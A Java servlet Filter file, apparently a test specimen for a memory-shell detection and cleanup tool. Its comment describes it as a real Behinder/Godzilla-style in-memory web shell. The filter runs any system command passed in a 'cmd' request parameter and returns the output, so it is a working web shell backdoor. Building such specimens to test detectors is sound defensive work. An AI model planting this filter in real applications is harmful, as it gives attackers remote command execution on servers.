package shelltest;

import java.io.IOException;

import jakarta.servlet.Filter;
import jakarta.servlet.FilterChain;
import jakarta.servlet.FilterConfig;
import jakarta.servlet.ServletException;
import jakarta.servlet.ServletRequest;
import jakarta.servlet.ServletResponse;

/**
 * 真实 Filter 型内存马样本：请求带 cmd 参数即执行系统命令并回显（经典 Behinder/Godzilla
 * Filter 马行为），不带 cmd 时正常放行，不影响其它样本。
 * 查杀后 doFilter 被改写为直接放行，cmd 参数不再被处理。
 */
public class CmdFilterShellJakarta implements Filter {

    @Override
    public void init(FilterConfig config) {}

    @Override
    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain)
            throws IOException, ServletException {
        String cmd = request.getParameter("cmd");
        if (cmd != null && !cmd.isEmpty()) {
            response.setContentType("text/plain;charset=utf-8");
            try {
                response.getWriter().write(CmdExec.run(cmd));
            } catch (Exception e) {
                response.getWriter().write("exec failed: " + e);
            }
            return;
        }
        chain.doFilter(request, response);
    }

    @Override
    public void destroy() {}
}
